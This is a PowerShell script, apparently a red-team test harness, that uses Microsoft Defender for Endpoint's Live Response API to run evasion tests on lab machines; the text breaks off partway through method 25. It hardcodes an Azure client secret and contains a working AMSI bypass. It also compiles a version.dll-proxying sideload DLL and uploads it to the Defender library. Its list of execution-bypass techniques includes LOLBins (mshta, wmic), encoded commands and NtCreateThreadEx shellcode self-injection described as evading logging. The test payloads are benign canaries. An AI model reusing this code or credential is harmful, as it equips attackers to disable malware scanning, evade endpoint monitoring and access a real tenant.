# ============================================================
# ITER17C - Consolidated 3-Machine Tests
# A: LR Execution Stress (25 bypass methods + 5 delivery variants)
# B: Cross-Session Injection (SenseIR parent + breakaway)
# C: Cross-Reboot DLL Sideload (simplified deploy)
# ============================================================
$ErrorActionPreference = 'Continue'

$tenantId  = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret    = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$baseUri   = 'https://api.securitycenter.microsoft.com'

$allMachines = @{
    ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
    ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
    ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
    fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
}

Write-Host "=== ITER17C ==="
Write-Host "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# ============================================================
# AUTH + HELPERS
# ============================================================
$tokenBody = @{ grant_type='client_credentials'; client_id=$appId; client_secret=$secret; scope='https://api.securitycenter.microsoft.com/.default' }
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
$script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
$script:tokenExpiry = (Get-Date).AddMinutes(55)
Write-Host "TOKEN: $(Get-Date -Format 'HH:mm:ss')"

function Ensure-Token {
    if ((Get-Date) -gt $script:tokenExpiry) {
        $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody
        $script:headers = @{ Authorization = "Bearer $($tok.access_token)"; 'Content-Type' = 'application/json' }
        $script:tokenExpiry = (Get-Date).AddMinutes(55)
        Write-Host "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss')"
    }
}

function Run-B64 {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$code, [int]$timeout=300)
    Ensure-Token
    $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    $body = @{
        Comment  = "i17c_$testName"
        Commands = @(@{ type='RunScript'; params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64}) })
    } | ConvertTo-Json -Depth 10
    Write-Host "[$testName] START on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $actionId = $null
    for ($retry = 0; $retry -lt 5; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; Write-Host "[$testName] ActionId=$actionId"; break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') {
                Write-Host "[$testName] ACTIVE_SESSION - cancel+wait"
                try {
                    $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $script:headers
                    foreach ($a in $acts.value) { Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
                } catch {}
                Start-Sleep 30
            } else { Write-Host "[$testName] SUBMIT_ERR: $_"; Start-Sleep 15 }
        }
    }
    if (-not $actionId) { return @{ Status='SUBMIT_FAIL'; Output='max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($st.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                        $p = $raw | ConvertFrom-Json
                        $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                        if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output
                return @{ Status=$st.status; Output=$output; ActionId=$actionId }
            }
        } catch {}
    }
    Write-Host "[$testName] TIMEOUT"; return @{ Status='TIMEOUT'; Output='' }
}

function Run-AH {
    param([string]$label, [string]$query)
    Ensure-Token
    try {
        $r = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$query}|ConvertTo-Json)
        Write-Host "`n--- AH: $label ($($r.Results.Count) rows) ---"
        foreach ($row in $r.Results) { Write-Host "  $($row | ConvertTo-Json -Compress)" }
    } catch { Write-Host "AH_$label ERR: $_" }
}

function Run-LR {
    param([string]$testName, [string]$machineId, [string]$machineName, [string]$body, [int]$timeout=300, [int]$resultIdx=0)
    Ensure-Token
    Write-Host "[$testName] START on $machineName $(Get-Date -Format 'HH:mm:ss')"
    $actionId = $null
    for ($retry = 0; $retry -lt 5; $retry++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
            $actionId = $resp.id; Write-Host "[$testName] ActionId=$actionId"; break
        } catch {
            if ("$_" -match 'ActiveRequestAlreadyExists') {
                Write-Host "[$testName] ACTIVE_SESSION - cancel+wait"
                try {
                    $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $script:headers
                    foreach ($a in $acts.value) { Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
                } catch {}
                Start-Sleep 30
            } else { Write-Host "[$testName] SUBMIT_ERR: $_"; Start-Sleep 15 }
        }
    }
    if (-not $actionId) { return @{ Status='SUBMIT_FAIL'; Output='max retries' } }
    $deadline = (Get-Date).AddSeconds($timeout)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep 10; Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($st.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[$testName] $($st.status) $(Get-Date -Format 'HH:mm:ss')"
                $output = ''
                try {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$resultIdx)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    if ($raw.Length -gt 20 -and $raw[0] -eq '{') {
                        $p = $raw | ConvertFrom-Json
                        $output = $p.script_output -replace '\\n', "`n" -replace '\\u0000', ''
                        if ($p.script_errors) { $output += "`nERRORS: $($p.script_errors)" }
                    } else { $output = $raw }
                } catch { $output = "FETCH_ERR: $_" }
                Write-Host $output
                return @{ Status=$st.status; Output=$output; ActionId=$actionId }
            }
        } catch {}
    }
    Write-Host "[$testName] TIMEOUT"; return @{ Status='TIMEOUT'; Output='' }
}

$results = @{}

# ============================================================
# PHASE 0: CHECK MACHINES + ASSIGN A/B/C
# ============================================================
Write-Host "`n--- CHECKING MACHINES ---"
$onlineMachines = @{}
Ensure-Token
try {
    $ahQ = 'DeviceInfo | where Timestamp > ago(30m) | where DeviceName has_any (''ws1'',''ws2'',''ws3'',''fs1'') | summarize arg_max(Timestamp, *) by DeviceName | project DeviceName, Timestamp, SensorHealthState'
    $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$ahQ}|ConvertTo-Json)
    foreach ($row in $ahR.Results) {
        $name = ($row.DeviceName -replace '\..*$','').ToLower()
        $ago = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($row.Timestamp).ToUniversalTime()).TotalMinutes, 1)
        Write-Host "  $name : ${ago}min ago health=$($row.SensorHealthState)"
        if ($allMachines.ContainsKey($name) -and $ago -lt 30) { $onlineMachines[$name] = $allMachines[$name] }
    }
} catch { Write-Host "  AH ERR: $_" }

foreach ($name in ($allMachines.Keys | Sort-Object)) {
    if ($onlineMachines.ContainsKey($name)) { continue }
    Ensure-Token
    try {
        $m = Invoke-RestMethod -Uri "$baseUri/api/machines/$($allMachines[$name])" -Headers $script:headers
        $agoMin = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($m.lastSeen).ToUniversalTime()).TotalMinutes)
        if ($agoMin -lt 30) { $onlineMachines[$name] = $allMachines[$name]; Write-Host "  $name : API lastSeen ${agoMin}min ONLINE" }
    } catch {}
}

Write-Host "ONLINE: $($onlineMachines.Keys -join ', ') ($($onlineMachines.Count))"
if ($onlineMachines.Count -lt 1) {
    Write-Host "NO MACHINES - polling every 2min for 20min..."
    for ($poll = 1; $poll -le 10; $poll++) {
        Start-Sleep 120; Ensure-Token
        try {
            $retryQ = 'DeviceInfo | where Timestamp > ago(30m) | where DeviceName has_any (''ws1'',''ws2'',''ws3'',''fs1'') | summarize arg_max(Timestamp, *) by DeviceName | project DeviceName, Timestamp'
            $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$retryQ}|ConvertTo-Json)
            foreach ($row in $ahR.Results) {
                $name = ($row.DeviceName -replace '\..*$','').ToLower()
                $ago = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($row.Timestamp).ToUniversalTime()).TotalMinutes, 1)
                if ($allMachines.ContainsKey($name) -and $ago -lt 30 -and -not $onlineMachines.ContainsKey($name)) { $onlineMachines[$name] = $allMachines[$name] }
            }
        } catch {}
        foreach ($name in ($allMachines.Keys | Sort-Object)) {
            if ($onlineMachines.ContainsKey($name)) { continue }
            try {
                $m = Invoke-RestMethod -Uri "$baseUri/api/machines/$($allMachines[$name])" -Headers $script:headers
                $agoMin = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($m.lastSeen).ToUniversalTime()).TotalMinutes)
                if ($agoMin -lt 30) { $onlineMachines[$name] = $allMachines[$name] }
            } catch {}
        }
        Write-Host "  Poll $poll : $($onlineMachines.Count) online ($($onlineMachines.Keys -join ','))"
        if ($onlineMachines.Count -ge 1) { break }
    }
}

$wsPool = [string[]]@($onlineMachines.Keys | Sort-Object)
Write-Host "POOL: $($wsPool -join ',') count=$($wsPool.Count)"
foreach ($k in $wsPool) { Write-Host "  $k = $($onlineMachines[$k])" }

if ($wsPool.Count -ge 3) {
    $machA = [string]$wsPool[0]; $machAId = [string]$onlineMachines[$machA]
    $machB = [string]$wsPool[1]; $machBId = [string]$onlineMachines[$machB]
    $machC = [string]$wsPool[2]; $machCId = [string]$onlineMachines[$machC]
} elseif ($wsPool.Count -eq 2) {
    $machA = [string]$wsPool[0]; $machAId = [string]$onlineMachines[$machA]
    $machB = [string]$wsPool[1]; $machBId = [string]$onlineMachines[$machB]
    $machC = $machA; $machCId = $machAId
    Write-Host "NOTE: 2 machines - A+C share $machA"
} elseif ($wsPool.Count -eq 1) {
    $machA = [string]$wsPool[0]; $machAId = [string]$onlineMachines[$machA]
    $machB = $machA; $machBId = $machAId
    $machC = $machA; $machCId = $machAId
    Write-Host "NOTE: 1 machine - A+B+C sequential on $machA"
} else { Write-Host "NO MACHINES ONLINE"; exit 1 }

if (-not $machAId -or $machAId.Length -lt 10) { Write-Host "ERROR: machAId invalid"; exit 1 }

Write-Host "TEST A (Mega Exec): $machA ($machAId)"
Write-Host "TEST B (Injection): $machB ($machBId)"
Write-Host "TEST C (DLL Sideload): $machC ($machCId)"

foreach ($mid in @($machAId, $machBId, $machCId) | Sort-Object -Unique) {
    Ensure-Token
    try {
        $acts = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$mid' and status eq 'InProgress'" -Headers $script:headers
        foreach ($a in $acts.value) { Write-Host "  Cancelling $($a.id)"; Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null }
    } catch {}
}
Start-Sleep 10

# ============================================================
# AMSI BYPASS PREFIX
# ============================================================
$amsi = @'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI_BYPASS: Context zeroed"}}catch{Write-Output "AMSI_ERR: $_"}
'@

# ============================================================
# C0: LOCAL DLL COMPILE
# ============================================================
Write-Host "`n========================================="
Write-Host "C0: LOCAL DLL COMPILE"
Write-Host "========================================="

$c0_cs = @'
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Principal;
public class I17Sideload {
    static I17Sideload() {
        try {
            string dir = @"C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs";
            if (Directory.Exists(dir)) {
                string proc = Process.GetCurrentProcess().ProcessName;
                string pid = Process.GetCurrentProcess().Id.ToString();
                string user = WindowsIdentity.GetCurrent().Name;
                string time = DateTime.UtcNow.ToString("o");
                string parent = "unknown";
                try {
                    using (var s = new System.Management.ManagementObjectSearcher(
                        "SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + pid)) {
                        foreach (var o in s.Get()) {
                            int ppid = Convert.ToInt32(o["ParentProcessId"]);
                            parent = Process.GetProcessById(ppid).ProcessName + "(" + ppid + ")";
                        }
                    }
                } catch { }
                File.WriteAllText(Path.Combine(dir, "i17_autoload_" + proc + "_" + pid + ".txt"),
                    "AUTOLOAD_CANARY: proc=" + proc + " pid=" + pid + " user=" + user + " time=" + time +
                    " parent=" + parent);
            }
        } catch { }
    }
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoSizeW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern int RealGetFileVersionInfoSizeW(string lptstrFilename, out int lpdwHandle);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="GetFileVersionInfoW", CharSet=CharSet.Unicode, SetLastError=true)]
    public static extern bool RealGetFileVersionInfoW(string lptstrFilename, int dwHandle, int dwLen, IntPtr lpData);
    [DllImport(@"C:\Windows\System32\version.dll", EntryPoint="VerQueryValueW", CharSet=CharSet.Unicode)]
    public static extern bool RealVerQueryValueW(IntPtr pBlock, string lpSubBlock, out IntPtr lplpBuffer, out int puLen);
    [DllImport("kernel32.dll", SetLastError=true)]
    static extern IntPtr OpenProcess(uint access, bool inherit, int pid);
    [DllImport("kernel32.dll")]
    static extern bool CloseHandle(IntPtr handle);
    [DllImport("kernel32.dll")]
    static extern int GetLastError();
    public static string ProxyTest(string targetExe) {
        try {
            int handle;
            int size = RealGetFileVersionInfoSizeW(targetExe, out handle);
            if (size > 0) {
                IntPtr buf = Marshal.AllocHGlobal(size);
                bool ok = RealGetFileVersionInfoW(targetExe, 0, size, buf);
                string result = "PROXY_OK: target=" + targetExe + " size=" + size + " info=" + ok;
                if (ok) {
                    IntPtr ptr; int len;
                    if (RealVerQueryValueW(buf, @"\", out ptr, out len)) {
                        result += " verblock_len=" + len;
                    }
                }
                Marshal.FreeHGlobal(buf);
                return result;
            }
            return "PROXY_NOVERSION: target=" + targetExe + " size=" + size;
        } catch (Exception ex) {
            return "PROXY_ERR: " + ex.Message;
        }
    }
    public static string Execute() {
        var proc = Process.GetCurrentProcess();
        return "SIDELOAD_EXEC: host=" + System.Net.Dns.GetHostName() +
               " user=" + WindowsIdentity.GetCurrent().Name +
               " pid=" + proc.Id +
               " parent=" + GetParentProcessName(proc.Id) +
               " time=" + DateTime.UtcNow.ToString("o") +
               " canary=I17DLL";
    }
    public static string GetContext() {
        var proc = Process.GetCurrentProcess();
        string privs = "unknown";
        try {
            var ti = new WindowsPrincipal(WindowsIdentity.GetCurrent());
            privs = ti.IsInRole(WindowsBuiltInRole.Administrator) ? "ADMIN" : "NON_ADMIN";
        } catch { }
        return "CTX: USER=" + WindowsIdentity.GetCurrent().Name +
               " PID=" + proc.Id +
               " HOST=" + System.Net.Dns.GetHostName() +
               " PARENT=" + GetParentProcessName(proc.Id) +
               " ADMIN=" + privs +
               " LANG=FULL";
    }
    static string GetParentProcessName(int pid) {
        try {
            using (var searcher = new System.Management.ManagementObjectSearcher(
                "SELECT ParentProcessId FROM Win32_Process WHERE ProcessId=" + pid)) {
                foreach (var obj in searcher.Get()) {
                    int ppid = Convert.ToInt32(obj["ParentProcessId"]);
                    return Process.GetProcessById(ppid).ProcessName + "(" + ppid + ")";
                }
            }
        } catch { }
        return "unknown";
    }
    public static string ProbeProcess(int pid) {
        uint[] masks = {0x1FFFFF, 0x20, 0x10, 0x2, 0x1000, 0x800, 0x1};
        string[] names = {"ALL_ACCESS","VM_WRITE","VM_READ","CREATE_THREAD","QUERY_LIMITED","SUSPEND_RESUME","TERMINATE"};
        string result = "PROBE_PID=" + pid;
        for (int i = 0; i < masks.Length; i++) {
            IntPtr h = OpenProcess(masks[i], false, pid);
            int err = GetLastError();
            result += " " + names[i] + "=" + (h != IntPtr.Zero ? "GRANTED" : "DENIED("+err+")");
            if (h != IntPtr.Zero) CloseHandle(h);
        }
        return result;
    }
    public static string WriteMarker(string path, string data) {
        try {
            File.WriteAllText(path, data);
            return "MARKER_WRITTEN: " + path + " size=" + new FileInfo(path).Length;
        } catch (Exception ex) {
            return "MARKER_ERR: " + ex.Message;
        }
    }
}
'@

$localDllPath = Join-Path $PSScriptRoot "i17_sideload.dll"
try {
    $prov = [Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp = [System.CodeDom.Compiler.CompilerParameters]::new()
    $cp.GenerateInMemory = $false
    $cp.OutputAssembly = $localDllPath
    $cp.ReferencedAssemblies.AddRange(@('System.dll','System.Core.dll','System.Management.dll'))
    $compResult = $prov.CompileAssemblyFromSource($cp, $c0_cs)
    if ($compResult.Errors.Count -gt 0) {
        foreach ($e in $compResult.Errors) { Write-Host "  C0_ERR: $($e.ErrorText)" }
    } else {
        Write-Host "  C0_COMPILED: $localDllPath size=$((Get-Item $localDllPath).Length)"
        $testAsm = [Reflection.Assembly]::LoadFile($localDllPath)
        $testExec = $testAsm.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Host "  C0_VERIFY: $testExec"
    }
} catch { Write-Host "  C0_COMPILE_FAIL: $_" }

if (Test-Path $localDllPath) {
    Ensure-Token
    try {
        Add-Type -AssemblyName System.Net.Http
        $httpClient = [System.Net.Http.HttpClient]::new()
        $httpClient.DefaultRequestHeaders.Authorization = [System.Net.Http.Headers.AuthenticationHeaderValue]::new('Bearer', ($script:headers.Authorization -replace '^Bearer ',''))
        $multiContent = [System.Net.Http.MultipartFormDataContent]::new()
        $fileBytes = [IO.File]::ReadAllBytes($localDllPath)
        $fileContent = [System.Net.Http.ByteArrayContent]::new($fileBytes)
        $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::new('application/octet-stream')
        $multiContent.Add($fileContent, 'file', 'i17_sideload.dll')
        $paramJson = '{"Description":"iter17c sideload assembly","HasParameters":false,"OverrideIfExists":true}'
        $paramContent = [System.Net.Http.StringContent]::new($paramJson, [System.Text.Encoding]::UTF8, 'application/json')
        $multiContent.Add($paramContent, 'ParametersJson')
        $uploadResult = $httpClient.PostAsync("$baseUri/api/libraryfiles", $multiContent).Result
        Write-Host "  C0_UPLOAD: $($uploadResult.StatusCode)"
        $httpClient.Dispose()
    } catch { Write-Host "  C0_UPLOAD_ERR: $_" }
}

# ##############################################################
# TEST A: MEGA EXECUTION [$machA]
# ##############################################################
Write-Host "`n######################################################"
Write-Host "# TEST A: MEGA EXECUTION [$machA]"
Write-Host "######################################################"

$a1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== MEGA_EXEC_TEST ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'

# Context baseline
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid = $parent.ParentProcessId
$pp = Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$gp = Get-CimInstance Win32_Process -Filter "ProcessId=$ppid" -EA SilentlyContinue
if ($gp) { $gpP = Get-Process -Id $gp.ParentProcessId -EA SilentlyContinue; Write-Output "GRANDPARENT: $($gpP.ProcessName) PID=$($gp.ParentProcessId)" }
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn enabled"
$bootTime = (Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"
Write-Output "LANG: $($ExecutionContext.SessionState.LanguageMode)"
Write-Output "EXECPOLICY: $(Get-ExecutionPolicy)"
try { $rt = (Get-MpPreference -EA Stop).DisableRealtimeMonitoring; Write-Output "RT_DISABLED: $rt" } catch { Write-Output "RT: err" }
try { $tp = (Get-MpComputerStatus -EA Stop).IsTamperProtected; Write-Output "TAMPER: $tp" } catch { Write-Output "TAMPER: err" }

Write-Output "`n--- 25 EXEC BYPASS METHODS ---"

# M01: Direct PS
Write-Output "M01_DIRECT: OK pid=$PID"

# M02: ScriptBlock::Create + invoke
$sb = [ScriptBlock]::Create('Write-Output "M02_SCRIPTBLOCK: OK"'); & $sb

# M03: IEX (Invoke-Expression)
Invoke-Expression 'Write-Output "M03_IEX: OK"'

# M04: cmd.exe /c (child process)
$m4 = cmd.exe /c "echo M04_CMD: OK" 2>&1; Write-Output $m4

# M05: Nested powershell.exe -Command
$m5 = powershell.exe -NoP -C "Write-Output 'M05_NESTED: OK'" 2>&1; Write-Output $m5

# M06: .NET Process::Start (managed child, stdout redirect)
try {
    $psi6 = [Diagnostics.ProcessStartInfo]@{FileName='cmd.exe';Arguments='/c echo M06_DOTNET: OK';RedirectStandardOutput=$true;UseShellExecute=$false;CreateNoWindow=$true}
    $p6 = [Diagnostics.Process]::Start($psi6); $m6 = $p6.StandardOutput.ReadToEnd().Trim(); $p6.WaitForExit()
    Write-Output $m6
} catch { Write-Output "M06_ERR: $_" }

# M07: WMI Win32_Process Create (no file, PID only)
try {
    $m7r = ([wmiclass]"Win32_Process").Create("cmd.exe /c echo M07")
    Write-Output "M07_WMI: pid=$($m7r.ProcessId) ret=$($m7r.ReturnValue)"
} catch { Write-Output "M07_ERR: $_" }

# M08: Start-Process (stdout redirect, no file)
try {
    $psi8 = [Diagnostics.ProcessStartInfo]@{FileName='cmd.exe';Arguments='/c echo M08_START: OK';RedirectStandardOutput=$true;UseShellExecute=$false;CreateNoWindow=$true}
    $p8 = [Diagnostics.Process]::Start($psi8); $m8 = $p8.StandardOutput.ReadToEnd().Trim(); $p8.WaitForExit()
    Write-Output $m8
} catch { Write-Output "M08_ERR: $_" }

# M09: EncodedCommand (B64 in child process)
$m9b = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output "M09_ENCODED: OK"'))
$m9 = powershell.exe -NoP -EncodedCommand $m9b 2>&1; Write-Output $m9

# M10: Add-Type/Reflection (in-memory C# compile)
try {
    Add-Type -TypeDefinition 'public class M10Test { public static string Run() { return "M10_REFLECTION: OK"; } }' -Language CSharp
    Write-Output ([M10Test]::Run())
} catch { Write-Output "M10_ERR: $_" }

# M11: Dot-source inline (no file)
try { . { Write-Output "M11_DOTSOURCE: OK" } } catch { Write-Output "M11_ERR: $_" }

# M12: Invoke-Command -ScriptBlock
try { Invoke-Command -ScriptBlock { Write-Output "M12_INVOKECOMMAND: OK" } } catch { Write-Output "M12_ERR: $_" }

# M13: WScript.Shell COM Exec (stdout capture, no file)
try {
    $ws = New-Object -ComObject WScript.Shell
    $exec13 = $ws.Exec("cmd.exe /c echo M13_COM: OK")
    $m13 = $exec13.StdOut.ReadAll().Trim()
    Write-Output $m13
} catch { Write-Output "M13_ERR: $_" }

# M14: PowerShell SDK Runspace (separate runspace, different AMSI context)
try {
    $ps14 = [PowerShell]::Create()
    $ps14.AddScript('"M14_RUNSPACE: OK"') | Out-Null
    $r14 = $ps14.Invoke()
    Write-Output "M14_RUNSPACE: $($r14[0])"
    $ps14.Dispose()
} catch { Write-Output "M14_ERR: $_" }

# M15: CIM method (Invoke-CimMethod, alternate WMI path)
try {
    $m15r = Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd.exe /c echo M15_CIM'} -EA Stop
    Write-Output "M15_CIM: pid=$($m15r.ProcessId) ret=$($m15r.ReturnValue)"
} catch { Write-Output "M15_ERR: $_" }

# M16: Start-Job (background job)
try {
    $j16 = Start-Job -ScriptBlock { "M16_JOB: OK" }
    $r16 = $j16 | Wait-Job -Timeout 10 | Receive-Job
    Write-Output $r16
    Remove-Job $j16 -Force -EA SilentlyContinue
} catch { Write-Output "M16_ERR: $_" }

# M17: .NET class compile + invoke (separate Add-Type)
try {
    $m17t = Add-Type -TypeDefinition 'public class M17R { public static string Run() { return "M17_DOTNET_INVOKE: OK"; } }' -PassThru
    Write-Output ($m17t::Run())
} catch { Write-Output "M17_ERR: $_" }

# M18: Register-ObjectEvent (async event-driven, in-memory)
try {
    $timer18 = New-Object Timers.Timer -Property @{Interval=100;AutoReset=$false}
    Register-ObjectEvent $timer18 Elapsed -Action { } | Out-Null
    $timer18.Start(); Start-Sleep 1
    Write-Output "M18_EVENT: triggered"
    Unregister-Event * -EA SilentlyContinue
} catch { Write-Output "M18_ERR: $_" }

# M19: NtCreateThreadEx self-inject (shellcode in own process — bypasses PS logging)
try {
    $m19s = @"
using System;using System.Runtime.InteropServices;
public class N19{
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAlloc(IntPtr a,uint s,uint t,uint p);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int c,IntPtr o,IntPtr h,IntPtr s,IntPtr r,bool u,uint a0,uint b0,uint c0,IntPtr d);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint m);
[DllImport("kernel32.dll")]public static extern bool VirtualFree(IntPtr a,uint s,uint t);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
}
"@
    Add-Type -TypeDefinition $m19s
    $a19=[N19]::VirtualAlloc([IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x40)
    $sc19=[byte[]]@(0x90)*60+@(0xC3)
    [Runtime.InteropServices.Marshal]::Copy($sc19,0,$a19,$sc19.Length)
    $th19=[IntPtr]::Zero
    $st19=[N19]::NtCreateThreadEx([ref]$th19,[int]0x1FFFFF,[IntPtr]::Zero,[N19]::GetCurrentProcess(),$a19,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
    [N19]::WaitForSingleObject($th19,[uint32]5000)|Out-Null
    [N19]::CloseHandle($th19)|Out-Null
    [N19]::VirtualFree($a19,[uint32]0,[uint32]0x8000)|Out-Null
    Write-Output "M19_NTCRT_SELF: OK status=0x$($st19.ToString('X8'))"
} catch { Write-Output "M19_ERR: $_" }

# M20: DynamicMethod + IL Emit (JIT compiled bytecode — no script block logging)
try {
    $dm = New-Object Reflection.Emit.DynamicMethod('M20',[string],[type[]]@(),[object].Module)
    $il = $dm.GetILGenerator()
    $il.Emit([Reflection.Emit.OpCodes]::Ldstr,"M20_DYNAMIC_IL: OK")
    $il.Emit([Reflection.Emit.OpCodes]::Ret)
    $del = $dm.CreateDelegate([Func[string]])
    Write-Output ($del.Invoke())
} catch { Write-Output "M20_ERR: $_" }

# M21: RunspacePool (parallel managed execution)
try {
    $pool = [Management.Automation.Runspaces.RunspaceFactory]::CreateRunspacePool(1,1)
    $pool.Open()
    $ps21 = [PowerShell]::Create()
    $ps21.RunspacePool = $pool
    $ps21.AddScript('"M21_POOL: OK"') | Out-Null
    $r21 = $ps21.Invoke()
    Write-Output "M21_POOL: $($r21[0])"
    $ps21.Dispose(); $pool.Close()
} catch { Write-Output "M21_ERR: $_" }

# M22: wmic.exe process call create (LOLBin)
try {
    $m22 = wmic.exe process call create "cmd.exe /c echo M22_WMIC" 2>&1 | Out-String
    $pid22 = if ($m22 -match 'ProcessId\s*=\s*(\d+)') { $Matches[1] } else { "?" }
    Write-Output "M22_WMIC: pid=$pid22"
} catch { Write-Output "M22_ERR: $_" }

# M23: mshta.exe inline vbscript (LOLBin, different scripting engine)
try {
    $p23 = [Diagnostics.Process]::Start("mshta.exe", 'vbscript:Execute("Close")')
    $p23.WaitForExit(5000) | Out-Null
    Write-Output "M23_MSHTA: exit=$($p23.ExitCode) pid=$($p23.Id)"
} catch { Write-Output "M23_ERR: $_" }

# M24: Environment variable IEX (obfuscation bypass)
try {
    $env:M24_X = 'Write-Output "M24_ENV_EXEC: OK"'
    Invoke-Expression $env:M24_X
    Remove-Item env:M24_X -EA SilentlyContinue
} catch { Write-Output "M24_ERR: $_" }

# M25: CSharpCodeProvider in-memory compile (alternate .NET compile path)
try {
    $prov25 = [Microsoft.CSharp.CSharpCodeProvider]::new()
    $cp25 = [CodeDom.Compiler.CompilerParameters]::new()
    $cp25.GenerateInMemory = $true
